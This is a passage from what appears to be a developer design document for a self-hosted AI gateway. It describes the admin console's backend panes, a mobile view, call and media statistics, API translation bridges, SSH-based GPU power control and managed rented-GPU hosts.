the status blocks (`_facet_status`: badges, routing, the drain/cancel/bring-online
actions — respecting the power lock —, restart ComfyUI, RunPod probe) and the facets
table outside it and keyed. Every pane opens with ONE header line (`_pane_head`, `.phead`,
sticky in the detail column; the backend's name bar above scrolls away): title left, the
tab's Save top-right. That Save sits OUTSIDE its form (the live status strip comes between
them), so it names the form (`form="gf-|ff-|pf-<pid>"`, `_general_form_id` /
`_facet_form_id` / `_power_form_id`) — the POST is the form's own, and implicit
submission still finds it as the form's default button. A pane with a second form (the
managed host's settings, a RunPod volume) heads that section with `.sechead`, its own
button right-aligned. A facet's live state and the power control's are ONE strip
(`.fstrip`) under the header: state + facts left, small secondary actions right
(Restart ComfyUI and Switch off in the danger style). The Power tab reads header →
strip → Settings form → Key and host key → the explanation (`_POWER_NOTE`).
`test_backends_pane_layout.py`. A composite account
(`DYNAMIC_CATALOG_TYPES`) stays ONE facet with ONE table symbol; its form heads two
`fieldset.tblock` sections, **Chat** (llm + sampling) and **Media** (cloud) — every field
still rendered, nothing new stored — and its status block shows one badge per side
(`_side_badges`, from `catalog_sides`; an empty side of a healthy account is warn), so
"chat works, media catalog empty" is visible; the table tooltip carries the same counts
(`_side_fact` in `_facet_facts`). A RunPod facet's tab
carries, below its form, its volume (`_runpod_volume_block`: the volume's card, live,
and its own form, `/ui/volumes/save` with hidden `bid`; no volume → "Create a volume",
used once chosen in the facet's `volume` select). Volume actions come back to that
tab (`_vol_back`); removing the facet never touches the volume. The page is live when
the old list was (draining 4 s, scan 2 s, host/volume/power busy or probing 3 s) AND
while a backend or a standalone card is open (5 s); refused saves and the
new-backend/managed-host editors are static. The
General form posts `/ui/backends/host-save2` (`backend_host_save2`: rename via
`store.rename_backend_host`, refused for a managed host's row; address, label,
`max_concurrent`, `discovery_interval_s`, `parallel_facets` — absent = on; the four GPU
flags only with a ComfyUI facet; blank number = unset). A facet form posts
`/ui/backends/save` with hidden `orig`, `host_row` and `groups` — the FIELD GROUPS it
renders (`_facet_groups`: core, models; llm + sampling for OpenAI-compatible and the
dynamic-catalog accounts; comfy; cloud; arliai; runpod; anthropic; `managed` on a facet
attached to a managed host — hidden `host_managed`, the remote port, for openai
svc_setup/svc_start/svc_health; never `power`: since phase 5b the power fields are the
Power tab's). `backend_save` reads ONLY the posted groups (`_posted_groups`; none
posted = every group, power included — the legacy full-form contract; an explicit list
never carries `power`) — a group it does not post keeps every stored value, its type
clean-up included, because an absent field reads as CLEARED. The URL field shows ''
with the derived default as grey placeholder (`store.derive_facet_url`) when the stored
url is blank or equal to it; Save stores "" there and refuses a blank url where no
default exists. An unticked cost tier never ADDS `paid: false` to a facet without the
key (absent = unpaid; a stored value is kept as the box says) — an untouched Save
changes nothing (`test_backends_untouched_save.py`). "+ New" (`/ui/backends/host-new`: name, address, an optional first
type; its kind bar `_new_kind_bar` offers "Managed host (rented GPU)" → `?mhost_new=1`)
and `+` create a DISABLED facet (`_add_facet`; on a managed row `_add_managed_facet`,
see Managed hosts → Console) named the row, else
`<row>-<type>`, then `-2`, … — unique per (name, type) and per (name, generation kind)
(`_free_facet_name`); a vendor type on an empty address sets the vendor's host as
address. "Delete backend" (`/ui/backends/host-delete`) only for a row without facets
that is no managed host's (the button is disabled with the reason otherwise). Every
facet action redirects back to `?b=<row>&tab=<key>`; a refused save answers 400 with
its form as typed on its own tab (`data-tab-init`). Old `?edit=<type:name>` links open
the facet's row on its tab.
**Every console action is a POST** (`_POST_ACTIONS`; `register()` gives exactly those
routes `methods=["POST"]`): a GET link fires on anything that makes a browser navigate
(link preview, prefetch, a pasted URL). A GET to any POST-only /ui path (a bookmark, an
old script) gets a 405 CONSOLE page with `Allow: POST` and a link back
(`_register_post_only_gets`, called LAST in `register()` so it derives the list from
the route table and stays out of the literal table the AST test reads) instead of
Starlette's bare JSON; it runs nothing. `_btn` renders any href to such a route as a
`<button form="gw-act" formaction=…>` — ONE empty form per page, emitted with
`_CONFIRM_JS` outside `<main>` (the morph never touches it), because the editors' ✕/∅
buttons sit INSIDE another form and a nested `<form>` is invalid HTML. The "+ Add …"
selects carry their URL in `data-post` and call `gwPost` (a throw-away submit button —
never a rewritten form `action`, which a back/forward-cache restore would then Save
into). Query values go through `_q` (`quote(safe="")`), never `_esc`: the HTML escape
split `a&b` into `a` plus a stray `amp;b`. `test_ui_post_only.py` walks the handlers
by AST (no GET route may reach a store/jobs write or a mutating callback — no
exceptions: `_autoresolve_ips` keeps its reverse-DNS names in memory, `_ip_dns`, and
only the Users page's *Save resolved names* POST stores them) and crawls the rendered pages (no
link, no `location.href` to an action). Editor forms carry `data-guard`: an edited one
left by anything but its own submit (an action, a nav tab) gets the browser's
unsaved-changes prompt; **Update workflow** applies the whole editor form before it
swaps the JSON (`_apply_update_form`, shared with Save) — and first ASKS: the click is
held, the whole form goes to `POST /ui/mapping/workflow-diff` (writes nothing; the
typed bindings are applied to a copy) and the `#gw-wfdiff` dialog shows the node-level
`_workflow_diff` (nodes added/removed/changed with each input's old → new value or link,
and every request field, pin and bypass that would go stale). *Replace workflow* clicks
the same button again with the hold lifted, so the update path is unchanged; a file the
update would refuse disables it (`_read_workflow_upload` is shared). A re-export from
the wrong tab used to replace the alias on the click and simply run from then on. The
request-field
drag-reorder SAVES the form — `update` builds the mapping in row order, so the DOM order
is the stored order. A refused create/save answers **400 with the form re-rendered as
typed** plus the reason (`_backends_view`/`_users_view`/`_mapping_view` take a `detail`
override; `_form_err`), never a bare page with "← Back" to an empty form: names that
exist (store OR config) are refused instead of merged/overwritten, a media-alias rename
onto a taken name saves the rest and says so (`&taken=`), and numbers go through
`_int_field`/`_float_field` — blank is the ONLY "unset", "1.5"/"-1"/"1e3" is an error
(a decimal comma is accepted for money). Voice ship targets are checked on Save with
main's own `parse_voice_target`/`_voice_dir_ok` (bound in). `test_ui_form_validation.py`.

### `mobile.py`

The phone view `/ui/m` (Create, Jobs, one job) — GET pages only; every write is an
existing console POST. Generating posts to `/ui/playground/generate` and Continue
editing to `/ui/playground/continue/{job}/{n}`, both with `ret=m`, so there is ONE
generate/mask/stash path (`admin.generate`) and the phone and the desktop share the
per-user upload stash (`_pg_images`) on purpose. `mobile.py` imports `admin`, never
`main`; `admin` registers its routes with a late import.
- Only the fields `mobile.fields` names are rendered (prompt, negative, seed, magic
  prompt, size, image slots); anything else is never sent, so the alias default holds
  (`test_mobile_fields`, `test_mobile_create`).
- `ret=m` comes back to `/ui/m` carrying only those fields (`mobile.return_query`);
  a refused submit re-renders the PHONE page as typed (`test_mobile_return`).
- A phone inpaint whose mask source photo is filled sends no width/height/format —
  the photo decides the size; a chip left on from text-to-image would resize the
  masked edit (`test_mobile_return.test_inpaint_sends_no_format_text_to_image_does`).
- Every kept upload is shown on its card with Remove: the stash is shared with the
  desktop, and a hidden kept picture would ride along unseen
  (`test_mobile_create.test_kept_upload_is_shown_and_removable`).
- Photos are shrunk in the browser to longest side 2048 px (JPEG 0.92) before upload;
  the mask is painted at that size. The full-screen editor lives outside `<main>` and
  the form is `data-live-skip`, so a running job's live tick never wipes it
  (`test_mobile_editor`); its mask is the desktop contract (black/white PNG, white =
  alpha ≥ 128).
- The desktop Playground and Media Jobs show "📱 Mobile view" only below 800 px
  (`.m-only`).

- **HEIC photos** (a phone camera's default): most browsers cannot decode them, and
  neither ComfyUI nor plain PIL can — a kept HEIC was stored as `in_0.png` and failed
  far away in LoadImage (Is a directory / unreadable). `generate()` turns every
  uploaded `img__` HEIC/HEIF (`admin._is_heif`, by the `ftyp` brand) into a JPEG
  (EXIF-upright, longest side 2048, `_heif_to_jpeg` in a worker thread, needs
  `pillow-heif`) and refuses an unreadable one with 400. The phone, when its browser
  cannot decode the picked file, POSTs it to `/ui/m/convert` (writes nothing) and uses
  the JPEG for the preview, the mask editor and the upload — `test_mobile_heic.py`.

- **Web app** (install to the home screen): `/m-app/manifest.webmanifest`,
  `/m-app/icon-{180,192,512}.png` (drawn by PIL once, cached) and `/m-app/sw.js` live
  OUTSIDE /ui — the browser fetches them without the session cookie, so behind the login
  guard a locked gateway answered the redirect and the browser just offered no install,
  silently. Scope `/ui/` (login, results, downloads stay in the app window), start
  `/ui/m`; the worker widens its scope via `Service-Worker-Allowed` and never answers
  a request itself. Android Chrome installs only from a secure origin: over plain HTTP
  set chrome://flags "Insecure origins treated as secure" — `test_mobile_app.py`.

### Media statistics — the job store, not the call log

A ComfyUI/cloud generation is a
JOB, not a forwarded call, so it never reaches `stats.calls` and every table in the
Statistic tab was blind to it (it looked unmeasured; it never was). `jobs.gen_stats_rows()`
aggregates done/failed/avg per alias+backend and `admin._media_gen_panel()` renders it
as **Media generation** — including the `routing` column, which is the live
`gen_speed` (median of the last 3 runs) the scheduler actually orders on (`main.gen_speed_info()`, bound into
admin), so "why did it pick THAT backend?" is answerable in the console instead of
from the source. `avg` counts DONE jobs only: averaging a three-second failure into a
two-minute render would make a broken backend look like the fastest one. The panel
shows even with `stats.enabled` off — its data does not come from stats. The job
LISTS carry the same estimate per row (`_job_dur_cell` → `_expected_dur_s`, the same
`jobs.median_duration` basis as the job view's ETA, memoised 60 s): a running row
reads `12.0 s / ~1.7 min`, so "stuck or just slow?" needs no click. The estimate is a
SIBLING of `.jdur` — `_JOB_TICK` overwrites that element's text every second.

### `stats.py`

Optional SQLite (WAL) call log + body store. The dashboard is
**in the `/ui` Statistic and Input & Routing tabs** (no separate port — the old standalone
:4001 server was folded into the console and its code removed; `stats.py` is data only,
admin renders). Zero new dependencies — keep it.
Bodies are files, never DB columns: `calls/<id>.json.gz` (gzip; `get_body` still reads
the plain `<id>.json` of older blobs), each side capped at `body_max_kb` (default 256 —
beyond it head + tail are kept, marked `_truncated`), deleted after
`body_retention_days` (default 14) by `prune_once` while the ROW stays — row retention
(`retention_days`, default 0 = forever) is separate because the aggregates and the
monthly cost quota read the rows. A refused call keeps its reason, not its request
(`store_request=False`): one agent retrying a refused 1 MB request stored it per retry.
Its preview is built from `main._ends_only(body)` — a stand-in whose JSON has the SAME
first/last 1024 characters at a bounded size — never from the whole body dumped on the
loop per refusal (`test_rejected_log.py`).
The row goes in with `has_body` in ONE autocommitted INSERT on a
`synchronous=NORMAL` connection (WAL: no fsync per call, never inconsistent).
`month_cost` (the monthly cost quota, asked on EVERY request of a capped user) is
answered from memory: `_month_sums` is seeded from the rows at `init()` for the
current UTC month and advanced by `_record_sync`; only an earlier month reads rows.
The `calls` row carries the applied `reasoning` control (shown in LLM Calls) and
the prompt-cache split `cache_read`/`cache_write` — both SUBSETS of
`input_tokens` (which stays the total the model processed), so
`input - read - write` is what was billed fresh. Fed by the adapters'
`_cache_of()` hook (Anthropic: `cache_read_input_tokens` /
`cache_creation_input_tokens`; OpenAI-shaped: `prompt_tokens_details.
cached_tokens`) on all four paths — streamed and not, both protocols.
`cache_trend()` buckets that per backend over 24h and drives the Statistic tab's
sparkline; a hit rate collapsing while input keeps rising is the signal that a
long Claude Code session started paying full price again. New columns are added
by the same `ALTER TABLE` migration list as the earlier ones (an existing prod
stats.db migrates in place; pre-existing rows read 0, never NULL).

Together's `pricing.cached_input` is already USD/million and is normalized to
`cache_read`; missing/null/empty rates remain absent, while an explicit zero is
free. The unchanged `_cost_usd` prices each input share independently. This fixes
78 measured Kimi K3 calls booked at $9.030153 rather than $2.1969498 despite 90.3%
cache hits. `test_call_cost.py` covers the measured total, unknown/free cache rates
and the existing priority of backend-reported costs. Historical rows require an
explicit, backed-up repair; restarting afterward reseeds the in-memory monthly
quota and clears aggregate memoization.

### `responses_bridge.py`

Pure Responses↔Chat translation functions (no
gateway state): `responses_to_chat` / `chat_to_responses` / `responses_stream`
(chat SSE → Responses SSE) and `response_shell()`, the ONE Responses-object
skeleton every state (completed / stream events / background queued-failed)
builds on. `main.py` keeps the endpoints, dispatch/parking, and background
mode; the adapter attaches `resp.parsed_json` so the bridge never re-parses
the raw body. Streamed `delta.tool_calls` are collected per slot (the Messages
bridge's index/id rule) and emitted as complete `function_call` items after the
message/reasoning items (`output_item.added` → `function_call_arguments.delta`/
`.done` → `output_item.done`); a stream that dies — an upstream exception, an
in-band `error` payload, or an end with neither `finish_reason` nor `[DONE]` — ends
in `response.failed`, never `completed` around a truncated text. In the request
direction, consecutive `function_call` items (and the assistant text of that turn)
become ONE assistant message — one message per call is a 400 on strict servers.
`test_responses_bridge.py`.

### `anthropic_bridge.py`

Pure Messages↔Chat translation (no gateway state,
no `main`/`adapters` imports): `messages_to_chat` / `chat_to_messages` /
`messages_stream` (chat SSE → Anthropic SSE) / `estimate_input_tokens` and
`message_shell()`. Used ONLY when a non-Anthropic backend serves `/v1/messages`;
an `anthropic` backend forwards verbatim (see `AnthropicAdapter`). Translation
policy: drop what is inert (`cache_control` unless the caller asks to keep it —
`keep_cache_control`, decided per backend by `OpenAIAdapter.keeps_cache_control` —,
history `thinking` blocks, server-side tools), raise `UnsupportedContent` → 400 where dropping would
silently answer about content the model never saw (documents/PDFs), and MOVE what
chat can carry elsewhere: images inside a `tool_result` (Claude Code's Read on an
image file) go into a user message right after the turn's tool messages, because
the chat `tool` role is text-only. A message carrying tool calls maps to
`stop_reason: tool_use` even when the backend said `stop` (Ollama and some
vLLM/LocalAI builds do) — `end_turn` there ends Claude Code's turn instead of
running the tool. Covered by
`test_anthropic_bridge.py` (stdlib `unittest` — a streaming tool-call bridge fails
silently rather than crashing).
The shared pure `_messages_usage` converts OpenAI total input to Anthropic fresh
input plus cache-read/write counters, clamping shares to conserve total input.
`_StreamNormalizer` keeps known cache details in public OpenAI usage but still
removes private cost metadata. JSON and terminal SSE use the same conversion;
native Anthropic passthroughs never enter it. A translated `message_start` reports
zero unknown input, not a preliminary estimate: the installed Claude Code client
retained that estimate when terminal fresh input was zero. Final usage supplies
the actual split, or the existing estimate fallback if upstream usage is unusable.
`test_anthropic_bridge.py` covers both paths, complete cache hits, invalid shares
and the zero-start contract; a real Claude Code smoke also confirmed fresh 0,
cache-read 100 and output 5 without retaining the initial prompt estimate.

### `openai_image_bridge.py`

Pure request/response plumbing for the OpenAI
image shims (`multipart_list`, `parse_size`, `coerce_scalar`, `images_uploads`
slot mapping, `images_response`); imports only the leaf `jobs`. `main.py`
keeps the endpoints and passes the alias's image `slots` in (one
`_gen_image_slots` lookup per request).

`images_response` keeps text/JSON results out of `data[]` (clients decode every entry
as media, 18c701a) and puts the FIRST text/plain result into every entry as OpenAI's
`revised_prompt` — the prompt a magic-prompt node really encoded (SaveText); no text
result → no field, read capped at 64 KB. `/v1/images/edits` routes the OpenAI `mask`
into a slot with the mask ROLE (`adapters.mask_slots`) after `maskedit.from_openai`
(any transparency → alpha decides, transparent = change; else luminance): the old
positional rule put it into the next slot, on an inpaint alias a REFERENCE image, and
the job succeeded. Multipart sends every field as a string, and ComfyUI reads a
BOOLEAN widget as `bool(value)` — `"false"` was ON; `adapters._apply_mapping` coerces a
string into a field whose workflow value is a bool. `tests/test_revised_prompt.py`.

Text results in the console (`admin._text_result_html`): the Media Playground result
column and the job page show a `text/*` artifact READABLE (capped 64 KB) below the
pictures instead of as a download card. `tests/test_text_results.py`.

### `reasoning.py`

Pure functions for the normalized thinking toggle, no
`main`/`adapters` imports (hot-reload/test-friendly). Rules are an ordered list
of `{match(model-glob), backends[], adapter, param}`; `resolve()` picks the
first rule whose glob matches AND whose backend-set contains the dispatch
backend, `apply()` rewrites a **copy** of the outgoing chat body per the chosen
`adapter` (`enable_thinking` / `reasoning_effort` / `nothink_token` / `prefill`
/ `none`) and returns the `x-reasoning-control` string. `none`/no-match →
`unsupported` (never fails). Rules live in `store` (settings key
`reasoning_rules`), are cached in `main.reasoning_rules` (refreshed on save via
`apply_reasoning_rules()`), and are edited in the `/ui` **Reasoning** tab.
Additionally a **per-alias default** (`alias_reasoning`, store settings; edited
in the chat-alias editor) supplies off/on when the client sends nothing — so
`tool`/`tool-thinking` can share one backend+model; an explicit client
`reasoning` always wins.

### `previewanim.py`

Injects a short looping idle animation into a rigged GLB for
the `/ui` inspection view ONLY (`add_idle(glb) → glb`), so bad skin weights show as
spikes/rings once it deforms. Pure struct/json on the glTF binary, append-only; the
result route applies it on `?anim=idle`, never to the delivered file.

Output IMAGES on the job page carry their real pixel size under the 260 px thumbnail
(`admin._image_dims`: PIL reads the header only, cached per path+size+mtime; anything
unreadable gets no caption, never an error) — pinned by `test_job_image_dims.py`.

`admin._glb_stats` reads just the JSON chunk once per artifact render and supplies
both the geometry line (`_glb_stats_html`) and native clip/skin metadata to
`_media_tag`. Media Playground results and Job detail GLBs play exported native
clips directly from the original artifact URL, with play/pause and a selector when
there are multiple clips. Clip labels are HTML-escaped; selection uses the viewer's
`availableAnimations` index, never a clip name embedded in JavaScript. Native motion
never requests `?anim=idle` and does not auto-rotate the camera. Only an inspection
of a skinned GLB without native clips asks for the diagnostic idle; static meshes
and unknown/unreadable metadata do not claim to have motion. Inline ES5 controls
need no newly inserted script, so the existing hoisted model-viewer module also
covers a queued→done live morph. `tests/test_admin_glb_preview.py` exercises both
result surfaces with actual stored GLBs, hostile/unnamed clip labels and the
header-only read boundary.

### `netscan.py`

The LAN scan behind Backends → *Scan network* (spec
`docs/superpowers/specs/2026-09-08-lan-scan-design.md`): pure (no `main`/`adapters`
imports, no module state, `fetch`/`resolve`/runner injected). `parse_ip_addr` derives
the /24 of every own IPv4 address (a shorter prefix is NARROWED, a /30 kept),
`expand_targets` caps at `HOST_CAP` 1024, `scan` TCP-connects (0.5 s, 256 parallel)
then `fingerprint`s every open port — `/v1/models` (openai; 401/403 = needs key) →
`/system_stats` (comfyui) → `/api/tags` (Ollama) — and `known_backend_for` matches
host+port against the configured list so a registered backend is named, not
re-offered. `main.start_scan`/`scan_status` own the ONE task and the settings
`scan_cidrs`/`scan_ports`; `admin._scan_panel` renders it live (`data-sk="scan"`),
*Add* (`_scan_add_link`) opens "+ New" prefilled (name, address = the finding's host,
type, its URL — stored on the facet only when it is not the derived one — and `local`
for an OpenAI-compatible find). Manual only, never writes the store.

### `power.py` — backend power control

(spec `2026-11-12-backend-power-control-design.md`, local only.) Some backends sit on
hardware a person switches off by hand — the first is an RTX 4070 eGPU on USB4 behind a
ComfyUI. Cutting its power while the OS still holds the device is a surprise removal:
with NVIDIA 595 the PCIe hotplug thread then hangs in the driver holding the global
rescan lock (measured 2026-11-12: Xid 79 + 154, the card was never seen again, and only
a reboot of the host helped — which also takes down the OTHER backends there). A
host-side script detaches the device cleanly first; the gateway drains the backend,
runs that script and says WHEN the power may be cut. The switch stays manual; nothing
in code is device-specific.

**The contract** (`power.COMMANDS`/`TIMEOUTS`, the only remote commands ever sent —
no admin text reaches an argv): `status --json` 60 s, `off --stop-ct --json` 240 s,
`on --start-ct --json` 360 s. One JSON object on stdout (the LAST line that parses as
one), diagnostics on stderr; exit 0 ok|absent|ready, 1 busy|absent (on: not on the
bus), 2 hung, 3 call error (a gateway bug), 4 error|degraded. `parse_result(action, rc,
stdout, stderr)` is the one judge: **only `safe_to_power_off == true` on a successful
`off` is `safe`** (an `off` exit 0 without it is an error, so the green banner never
appears by accident); `hotplug_hung: true` is `hung` whatever the exit code; stdout
without a JSON object is an error; ssh's own exit 255 is `unreachable` (an on-demand
host that is off is a state, F3) unless its stderr names a host-key or key refusal,
which need the operator; sshrun's timeout (124) is an error — the device state is
unknown. `off_state`/`on_state`/`status_state` map an outcome onto the state.

**Configuration** (backend entry, form → Behavior → "Power control", rendered for
EVERY type — a field not rendered is read as cleared): `power_ssh` (`user@host`, the
feature's switch; `power.target_ok`), `power_ssh_port` (blank = 22), `power_script`
(display only: the suggested `authorized_keys` line `restrict,command="<script>
--ssh-forced" ssh-ed25519 … ai-hub-power-<backend>`; `power.script_ok` keeps quotes and
spaces out of it). One ed25519 key PER BACKEND (each device has its own forced command)
at `<datadir>/power-keys/<name>-<type>.key` (`power.file_slug`; `sshrun.keygen`),
generated after a Save that set `power_ssh` (`power_keys_ensure` from
`apply_backend_change`, and at boot) or by the form's "Generate key" — never by a page
view. The host key is pinned like the LAN source's: "Fetch host key" (`power_scan`:
`ssh-keyscan -t ed25519 -p <port> -- host`, `hostctl.parse_keyscan` against
`power.known_hosts_name` — `[host]:port` off port 22, or the pin would never match the
connect) keeps the fingerprint in memory; "Confirm" (`power_pin`) writes
`<datadir>/power-known_hosts/<name>-<type>` (0600, atomic) only for the fingerprint the
button carried. `_power_ready` refuses every ssh action without key or pin, or with a
pin for another host/port ("confirm the host key first"). ssh runs as
`sshrun.exec_argv(key, pin, user@host, port, <fixed command>, strict="yes")` —
`-F /dev/null`, BatchMode, IdentitiesOnly, ending `-- user@host <cmd>`. Both
directories are in `.gitignore` and BOTH `deploy.sh` exclude lists
(`test_hostctl.test_deploy_and_gitignore_exclude_keys`).

**State** (main `_power_states`, persisted as store setting `power_state` {bid: record},
a `_BULK_SETTINGS` key): `on`, `draining`, `switching_off`, `off`, `busy`, `hung`,
`error`, `switching_on`, `starting`, `unreachable`. ONE action per backend
(`_power_tasks`; a second click is refused, `power.action_refusal`). At boot
`power.reconcile_boot` turns `draining`/`switching_off`/`switching_on` into `error`
"interrupted by gateway restart — run Status" — NEVER re-run (the device may be
anywhere in between); a `starting` record gets its watcher back.

**Switch off** (`power_action(bid, "off")` → `_power_off_flow`): records the pre-click
`enabled` and `t0`, and — if enabled — puts the backend into `_power_draining`
{bid: t0} (`time.monotonic()`). `is_draining` includes it, so LLM routing treats it as
a plain drain. Generation is where it differs: **a job keeps the backend when it was
ADMITTED before t0** (`run_generation` stamps `admitted` at its start and carries it
through `_run_gen_now`/`_run_gen_parked` into `_gen_routes(alias, gated, admitted)`,
whose `_power_keeps(admitted)` re-admits exactly those backends; `_entry_can_use`
memoises per (alias, that set)). Without it the drain removed the backend from the
2 s re-pick of parked jobs, and a job already waiting for that GPU failed as "no
healthy backend". A job admitted after t0 whose ONLY candidate it is gets a 503
"<backend> is being switched off" at once (`_power_held` adds it to `gated`,
`_gen_no_route_error` joins it; the text "'<alias>': <backend> is switched off and no
other backend can take it" — another candidate may merely be down) instead of parking
until the park timeout; with another candidate it simply goes there. The flow polls
(`_POWER_POLL_S`) until in-flight == 0 AND `power_waiting_jobs` == 0 (pre-t0 waiters in
`_gen_waiting` that could still run there — their own force/LoRA/exclude filters
applied) — the row shows "waiting for N jobs" live. **Order matters**: the queue is
copied ON the loop (`_gen_waiting_pool()`, passed in), the count runs in a thread, and
the in-flight count is read AFTER that hop. With the count read first, a pre-click job
that claimed the backend during the hop (claim and `_inflight_inc` are one synchronous
step) was in neither number, and disable + `off` ran under a job between its claim and
its prompt POST (review 2026-11-12). Then, with no await between, it disables
(`set_backend_enabled(bid, False)`, persisted, record `held=True`), leaves
`_power_draining` and runs `off`. `off` → `off` ("Safe to switch off now", backend
stays disabled); `busy` → the pre-click `enabled` comes back, with `backend_healthy`
reset (`off --stop-ct` may have stopped the service before the script found the device
busy — the pre-click "healthy" is stale) and `held` cleared (a note when the script
reports its container stopped); `hung` → red "Do NOT switch off", stays disabled,
nothing automatic; error/unreachable → `error`, stays disabled (the device state is
unknown). A failure BEFORE the disable restores routing. "Cancel" (state `draining`
only) cancels the task, leaves `_power_draining` and restores the power state the click
found (`prev_state`, not a blanket `on`). Every drain exit goes through
`_power_undrain(bid, t0)`: only the entry this flow began is removed — a cancelled task
resumes at its next await, and after a quick re-click the entry is the NEW flow's.

**Pre-click `enabled`**: a backend under a plain take-offline drain (`_draining`, not a
managed host's `_drain_hold`) counts as NOT enabled — `busy` must not re-enable what the
operator was taking offline — and gets no `_power_draining` entry (the plain drain
already keeps it out; its finalize disables it). A managed host's restart hold
(`_hold_routing`) also lives in `_draining`, and `_gen_routes` checks `_draining` before
the pre-click exception: during such a hold a pre-click job does NOT keep the backend
(it parks like everyone else until the hold ends) — accepted: the hold is short, and a
power-controlled device on a rented VM is not a real setup.

**Dispatch guard** (`_power_dispatch_ok`, in `_run_job` before every claim — the
designated first candidate and each failover target): a candidate list is computed
before awaits, and a pre-click job running on ANOTHER backend carries this one in its
failover tail, which the drain does not wait for. So a backend that is disabled (the
LIVE dict — a rebuild replaces them), in `power.NO_DISPATCH` (`switching_off`, `off`,
`hung`, `switching_on`) or `starting` without a healthy discovery is skipped there.
In `draining` a listed candidate is legit (lists made after t0 drop it unless the job
was admitted before; its claim is in-flight, which the drain waits for). A job whose
candidates were ALL skipped this way fails "'<alias>': <backend> was switched off
before the job could start there and no other backend can take it".

**Held off** (`_power_holds`: power control configured, backend disabled, and the
record `held` or state `off`/`hung`): only "Switched on again" (which runs
`on --start-ct`) may enable it. The console's ▶ is hidden and refused
(`console_set_backend_enabled`), and hostctl's `set_enabled` is `_host_set_enabled`,
which skips (and logs) an ENABLE while a power action runs or the backend is held — a
disable always goes through (the safe direction). While an action runs ▶ enable / ⊘
drain are refused (`console_set_backend_enabled` / `console_begin_drain`) and hidden.
Removing `power_ssh` from the backend is the way out when the script itself is
broken.

**Switched on again** (states off/hung/error/unreachable AND the backend disabled —
an enabled, serving backend whose last status said `unreachable` is refused and not
offered: the flow would mark it unhealthy and run `on` on a device nobody switched off
→ `_power_on_flow`): `on`;
ok → `backend_healthy[bid] = False` and `backend_error` cleared (a backend disabled
while healthy KEEPS that flag — enabled as is, it would be routed to before its service
is up), `starting` persisted, THEN `set_backend_enabled(bid, True)`, and
`_power_watch_start` waits for the first healthy discovery → `on`, or
`power.START_TIMEOUT_S` (10 min) → `error` "did not come up" (left enabled; unhealthy,
so routing skips it). absent → "device not found — is it powered on and its cable
connected?". **F4**: `refresh_backend` opens no fault while `_power_quiet(bid)`
(`starting`); a disabled backend is not polled anyway, so `off`/`hung` write none.

**Check status** (`_power_status_flow`, a POST — never a timer or page view: the
script starts `nvidia-smi`): stores the JSON (`power.summary`: present, driver, users,
ct status, safe_to_power_off, hotplug_hung) and maps the state (`status_state`;
unreachable is informational; a `starting` record keeps its state unless hung). For a
HELD backend a good answer without `safe_to_power_off` (device powered on again and
attached by the host) stays `off` with `safe` false — mapped to `on` it dropped
"Switched on again" and left the plain enable, which skips `on --start-ct`. The green
banner needs state `off` AND `safe`.

**Console**: `gateway_info`/`/health` carry `power` per configured backend
(`power_info`: state, message, waiting counts, summary, the running action and the
`_power_ready` refusal — memory plus two small files, no network) and the three config
fields (the config backend's editor falls back to that summary). Since backends v2
phase 5b the backend's **Power tab** (`admin._power_tab`; shown for a row with a facet
whose effective url is LAN — `adapters.is_lan_url` — and that is not attached to a
managed host, or that already carries `power_ssh`: `_power_facets`) holds it all:
live, `admin._power_line` of the power-carrying facet (state chip, the banners, the
count, buttons POSTing `/ui/backends/power?do=off|on|status|cancel`, or the refusal
instead of a dead button, keyed `data-k="pwr-<bid>"`) and `_power_keys_block` (public
key, the `authorized_keys` line with a copy button, Fetch/Confirm host key, Generate key
— `/ui/backends/power-key|power-scan|power-pin`, all in `_POST_ACTIONS`); under
`data-live-skip` ONE form, `/ui/backends/power-save` (`backend_power_save`): the facet
select (the carrier preselected) + power ssh / port / script, validated by
`_apply_power_fields` — the same function the legacy full-field `backend_save` uses.
The settings stay ON that facet (state, keys and pins are keyed by its backend id); a
second facet is refused while another carries `power_ssh` (clear it first — keys never
move silently). Every power action redirects to `?b=<row>&tab=power`; the Backends tab
is live (3 s) while an action runs or a backend is `starting`. A facet tab no longer
renders or posts the power fields. `test_power_control.py`,
`test_backends_tabs_5b.py`.

### Managed hosts

(spec `docs/superpowers/specs/2026-09-29-managed-hosts-design.md` on
top of `2026-09-27-thunder-comfyui-design.md`, both local only; the rulings R-K*/R-W*
and the ledger's M1–M5 are cited below). The MACHINE is its own level: a *managed
host* (store setting `managed_hosts` = `{name: {provider, options}}`) carries a
**provider** (Thunder Compute today, RunPod later) — whose API token is stored ONCE per
provider (`provider_token_<kind>`, below), not per host — and ANY backend attaches
to it by naming it as its `host` — a VM can carry several services (one ComfyUI plus
vLLM/llama-swap …). Six modules share the work: `thunder.py` (the provider's pure
half), `hostapi.py` (its HTTP half + the registry), `services.py` (what runs a backend
on the VM, by type), `hostctl.py` (one lifecycle controller per host), `sshrun.py`
(argv, tunnel, streams) and `modelsync.py` (which model files a ComfyUI alias needs).
It replaced the per-backend `thunder` block (none was ever stored: no migration; the old
`thunder_state` key is never read).

### `thunder.py`

The PURE half of the **Thunder Compute** provider and the shape of
the PROVIDER INTERFACE a second provider copies (duck-typed modules like
`meshy.py`/`tripo.py`, no ABC): `KIND` (`thunder`, the registry key and the key-file
prefix), `NAME` (shown in the Provider select, the card and the refusal texts),
`SSH_USER` (`ubuntu`), `STOP_MODE` (`snapshot` = stop is snapshot + delete; a RunPod-like
`native` stop that keeps the volume is NOT built — `hostctl._stop_run` is the one
place it would branch), `DEFAULT_TEMPLATE_NO_COMFY` (`base`), and the host form as
DATA: `OPTION_FIELDS` (gpu_type, num_gpus, vcpus, bootstrap_template, reserve_gb,
comfy_commit, nodes — key/label/type/choices/default/hint/min) read by
`options_of(form) → (options, errors, typed)`, which never raises and returns a VALID
value on every key (the field's default where a field is blank, absent or refused —
a stored typo would become the gpu_type, a "0" vcpus a 422 after the start began),
the refusals, and what was typed for re-rendering the form. Blank is the ONE unset;
ints are whole digits ≥ `min` (`1.5`/`-1`/`1e3`/`+2` refused), the commit a full
40-hex sha. `vcpus` defaults to `VCPUS_INCLUDED = ""` shown as "included" (the form may
send the word): the GPU configuration's smallest `vcpuOptions` entry — Thunder bills
every vCPU above it, and the old fixed 8 paid 2 extra on every l40 ($0.87/h instead of
$0.79/h, operator 2026-10-01). `vcpu_options`/`included_vcpus(specs, gpu, n)` read
every `/v2/specs` shape (counts as strings; None/[] when unknown); `resolve_options(
options, specs)` → `(copy, None)` | `(None, why)` resolves the blank at START (unknown
